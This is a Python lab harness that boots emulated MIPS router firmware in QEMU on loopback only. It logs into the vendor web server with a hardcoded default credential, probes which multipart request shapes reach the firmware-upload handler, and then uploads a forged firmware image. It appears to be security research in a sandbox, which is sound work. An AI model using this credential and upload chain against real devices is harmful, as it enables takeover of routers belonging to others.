#!/usr/bin/env python3
"""One QEMU VM, loopback-only forward. After the guest prints '=== LAB: READY FOR HTTP ===' the forged firmware is
uploaded through the vendor web server's own firmware-upload endpoint (what a browser on upload.htm does).
usage: python3 -I malta_web.py <workdir> <outdir> <timeout_s> <forged_image>"""
import sys, subprocess as sp, time, socket, signal, shlex, os, re
from pathlib import Path
w=Path(sys.argv[1]).resolve(); o=Path(sys.argv[2]).resolve(); limit=float(sys.argv[3]); evil=sys.argv[4]
k=Path.home()/'datasets/kernels/mipseb/vmlinux-4.19.0-21-4kc-malta'
def stop(signum,frame): raise SystemExit(128+signum)
for s in (signal.SIGHUP,signal.SIGTERM): signal.signal(s,stop)
def note(s): print(time.strftime('%FT%T%z'),s,flush=True)
mine=os.fsencode(str(w)+'/')
if mine in sp.run(['pgrep','-a','qemu-system'],capture_output=True).stdout: raise RuntimeError('this workspace already has a VM')
with socket.socket() as sock:
    sock.bind(('127.0.0.1',0)); port=sock.getsockname()[1]
cmd=['/usr/bin/qemu-system-mips','-M','malta','-cpu','24Kf','-m','256','-smp','1','-accel','tcg','-display','none','-monitor','none','-serial','stdio','-no-reboot',
     '-kernel',str(k),'-initrd',str(w/'malta.cpio.gz'),
     '-append','console=ttyS0,115200 rdinit=/lab/pre-init.sh rootfstype=ramfs loglevel=7 panic=1',
     '-nic',f'user,restrict=on,model=pcnet,net=192.168.0.0/24,host=192.168.0.2,hostfwd=tcp:127.0.0.1:{port}-192.168.0.1:80']
note(shlex.join(cmd)); (o/'malta-argv.txt').write_text(shlex.join(cmd)+'\n')
log=o/'console.log'
def curl(name,args,timeout=240):
    c=['curl','-q','--noproxy','*','--connect-timeout','5','--max-time',str(timeout),'-sS','-i','-H','Host: 192.168.0.1','-H','Expect:']+args+[f'http://127.0.0.1:{port}']
    note(shlex.join(c)); t=time.monotonic(); cp=sp.run(c,capture_output=True)
    (o/('http_'+name+'.txt')).write_bytes(cp.stdout); (o/('http_'+name+'.stderr')).write_bytes(cp.stderr)
    note(f'{name}: curl_rc={cp.returncode} {time.monotonic()-t:.1f}s out={len(cp.stdout)}B first={cp.stdout.splitlines()[:1]!r}')
    return cp.stdout
with log.open('wb') as out,(o/'qemu.stderr').open('wb') as err:
    p=sp.Popen(cmd,stdin=sp.DEVNULL,stdout=out,stderr=err); start=time.monotonic()
    try:
        (w/'malta.pid').write_text(str(p.pid)); note(f'pid={p.pid} host_port={port}')
        while p.poll() is None and time.monotonic()-start<limit:
            time.sleep(.5); raw=log.read_bytes()
            if b'=== LAB: READY FOR HTTP ===' in raw or b'Kernel panic' in raw: break
        raw=log.read_bytes(); note(f'elapsed={time.monotonic()-start:.1f} ready={b"READY FOR HTTP" in raw} qemu_exit={p.poll()}')
        # 1) /upload.htm without and with the vendor default web credential (decide on page content, not status code)
        curl('get_upload_noauth',['/upload.htm'],20)
        cred=['-u','admin:adminupvel']
        r=sp.run(['curl','-q','--noproxy','*','--connect-timeout','5','--max-time','20','-s','-H','Host: 192.168.0.1']+cred+[f'http://127.0.0.1:{port}/upload.htm'],capture_output=True)
        (o/'http_get_upload_adminupvel.txt').write_bytes(r.stdout)
        note(f'GET /upload.htm with {cred[1]}: {len(r.stdout)} bytes, contains formUpload={b"formUpload" in r.stdout}')
        bad=str(Path(evil).with_name('poc_bad.bin'))
        # probe which multipart shape boa's form handler accepts (tiny file, so every attempt is cheap)
        tiny=o/'tiny.bin'; tiny.write_bytes(b'\0'*16)
        def nonscript(): return log.read_bytes().count(b'POST to non-script disallowed.')
        ref=['-H','Referer: http://192.168.0.1/upload.htm']
        shapes={
         'v1_http11_binary_first':[],
         'v2_http10':['--http1.0'],
         'v3_submiturl_first':[],
         'v4_referer':ref,
         'v5_filename_fw_bin':ref+['--http1.0'],
        }
        chosen=None
        for name,extra in shapes.items():
            n0=nonscript()
            fields=['-F','binary=@'+str(tiny)+';type=application/octet-stream','-F','submit-url=/upload.htm']
            if name.startswith('v3') or name.startswith('v5'): fields=fields[2:]+fields[:2]
            if name.startswith('v5'): fields[1]='binary=@'+str(tiny)+';filename=fw.bin;type=application/octet-stream'
            r=sp.run(['curl','-q','--noproxy','*','--connect-timeout','5','--max-time','30','-s','-o','/dev/null','-w','%{http_code}','-H','Host: 192.168.0.1']+extra+cred+fields+[f'http://127.0.0.1:{port}/boafrm/formUpload'],capture_output=True)
            time.sleep(1); n1=nonscript()
            note(f'probe {name}: HTTP {r.stdout.decode()} curl_rc={r.returncode} non-script+{n1-n0}')
            if n1==n0 and chosen is None: chosen=(name,extra,fields)
        note(f'probe result: {chosen[0] if chosen else "no shape reached the form handler"}')
        if chosen:
            name,extra,fields=chosen
            for tag,f in (('bad',bad),('evil',evil)):
                fl=[x.replace(str(tiny),f) for x in fields]
                curl('post_formUpload_'+tag,extra+cred+fl,300)
                time.sleep(30)
        raw=log.read_bytes()
    finally:
        if p.poll() is None:
            p.terminate()
            try: p.wait(10)
            except sp.TimeoutExpired: p.kill(); p.wait()
        note(f'QEMU exit={p.returncode}')
        (o/'qemu-after.txt').write_bytes(b''.join(l for l in sp.run(['pgrep','-a','qemu-system'],capture_output=True).stdout.splitlines(True) if mine in l))
